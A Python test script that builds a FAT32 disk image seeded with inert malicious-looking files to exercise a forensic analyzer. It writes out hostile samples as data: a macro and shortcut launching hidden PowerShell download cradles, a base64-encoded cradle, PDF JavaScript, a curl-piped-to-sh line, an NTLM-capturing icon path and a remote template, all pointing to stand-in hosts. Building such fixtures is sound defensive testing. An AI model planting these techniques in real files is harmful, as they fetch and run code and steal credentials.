#!/usr/bin/env python3
"""Build a harmless FAT32 test image seeded with *inert* malicious-looking
artifacts (no working payloads) to exercise analyze_image.py.

   python3 tests/make_test_image.py tests/tmp/test.dd
Requires: mkfs.vfat (dosfstools) and mtools (mcopy, mdel), sfdisk. No root.
"""
import base64
import io
import subprocess
import sys
import tempfile
import zipfile
import zlib
from pathlib import Path


def ovba_literal_compress(src: bytes) -> bytes:
    """Valid MS-OVBA container using only literal tokens (no compression)."""
    out = bytearray(b"\x01")
    for i in range(0, len(src), 4096):
        chunk = src[i:i + 4096]
        body = bytearray()
        for j in range(0, len(chunk), 8):
            body.append(0)
            body += chunk[j:j + 8]
        hdr = 0x8000 | 0x3000 | (len(body) + 2 - 3)
        out += hdr.to_bytes(2, "little") + body
    return bytes(out)


def docm_with_macro_and_remote_template():
    vba = (b'Attribute VB_Name = "ThisDocument"\r\nSub AutoOpen()\r\n'
           b'  Set o = CreateObject("WScript.Shell")\r\n'
           b'  o.Run "powershell -w hidden -c iwr http://payload.test-evil.example/stage2"\r\nEnd Sub\r\n')
    fake_ole = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 504 + ovba_literal_compress(vba)
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w") as z:
        z.writestr("[Content_Types].xml", '<?xml version="1.0"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>')
        z.writestr("word/document.xml", '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">'
                   '<w:t>Invoice see https://portal.lookalike-bank.example/login</w:t></w:document>')
        z.writestr("word/_rels/settings.xml.rels",
                   '<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/'
                   'relationships/attachedTemplate" Target="http://templates.c2-server.example/t.dotm" '
                   'TargetMode="External"/></Relationships>')
        z.writestr("word/vbaProject.bin", fake_ole)
    return b.getvalue()


def pdf_with_js():
    js = zlib.compress(b"app.alert('x'); this.exportDataObject({cName:'a'}); "
                       b"app.launchURL('http://pdf-js.malicious.example/q', true);")
    return (b"%PDF-1.7\n1 0 obj << /Type /Catalog /OpenAction 2 0 R >> endobj\n"
            b"2 0 obj << /S /JavaScript /JS 3 0 R >> endobj\n"
            b"3 0 obj << /Length " + str(len(js)).encode() + b" /Filter /FlateDecode >>\nstream\n" + js +
            b"\nendstream endobj\n4 0 obj << /URI (https://uri-action.example.net/doc) >> endobj\n%%EOF\n")


def fake_pe():
    d = bytearray(1024)
    d[0:2] = b"MZ"
    d[0x3C:0x40] = (0x80).to_bytes(4, "little")
    d[0x4E:0x4E + 39] = b"This program cannot be run in DOS mode."
    d[0x80:0x84] = b"PE\x00\x00"
    d[0x84:0x86] = (0x8664).to_bytes(2, "little")
    d[0x98:0x9A] = (0x20B).to_bytes(2, "little")
    return bytes(d)


def lnk():
    hdr = b"L\x00\x00\x00\x01\x14\x02\x00\x00\x00\x00\x00\xc0\x00\x00\x00\x00\x00\x00\x46" + b"\x00" * 56
    args = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -w hidden -c iex(iwr http://lnk.badguy.example/a)"
    return hdr + args.encode("utf-16le")


def main(out):
    out = Path(out)
    out.parent.mkdir(parents=True, exist_ok=True)
    enc = base64.b64encode("IEX (New-Object Net.WebClient).DownloadString('http://b64.hidden-c2.example/p.ps1') # padding padding padding padding padding padding padding padding".encode("utf-16le")).decode()
    files = {
        "AUTORUN.INF": b"[autorun]\r\nopen=setup.exe /silent\r\nicon=setup.exe,0\r\nlabel=Photos\r\n",
        "Invoice.docm": docm_with_macro_and_remote_template(),
        "report.pdf": pdf_with_js(),
        "invoice.pdf.exe": fake_pe(),
        "holiday.jpg": fake_pe(),
        "Photos.lnk": lnk(),
        "update.ps1": f"powershell.exe -NoP -w hidden -enc {enc}\r\n".encode(),
        "desktop.ini": b"[.ShellClassInfo]\r\nIconFile=\\\\ntlm-catcher.attacker.example\\share\\icon.ico\r\n",
        "readme.txt": b"Visit www.innocent-site.example or mail bob@contact.example ; ns http://www.w3.org/2000/svg",
    }
    zb = io.BytesIO()
    with zipfile.ZipFile(zb, "w") as z:
        z.writestr("docs/run_me.js", "var s=new ActiveXObject('WScript.Shell');s.Run('cmd /c curl http://zip-js.example.org/x|sh');")
    files["archive.zip"] = zb.getvalue()

    with tempfile.TemporaryDirectory() as td:
        td = Path(td)
        size_mb = 64
        subprocess.run(["truncate", "-s", f"{size_mb}M", str(out)], check=True)
        subprocess.run(["sfdisk", "-q", str(out)], input=b"label: dos\nstart=2048, type=c\n", check=True)
        part = td / "part.img"
        subprocess.run(["truncate", "-s", f"{size_mb - 1}M", str(part)], check=True)
        subprocess.run(["mkfs.vfat", "-F", "32", "-n", "TESTUSB", str(part)], check=True, capture_output=True)
        for name, data in files.items():
            (td / name).write_bytes(data)
            subprocess.run(["mcopy", "-i", str(part), str(td / name), f"::/{name}"], check=True)
        (td / "secret.txt").write_bytes(b"exfil to https://deleted-drop.example.org/upload " + b"A" * 4000)
        subprocess.run(["mcopy", "-i", str(part), str(td / "secret.txt"), "::/secret.txt"], check=True)
        subprocess.run(["mdel", "-i", str(part), "::/secret.txt"], check=True)
        with open(out, "r+b") as f, open(part, "rb") as p:
            f.seek(2048 * 512)
            f.write(p.read())
    print(f"test image written: {out}")


if __name__ == "__main__":
    main(sys.argv[1] if len(sys.argv) > 1 else "tests/tmp/test.dd")
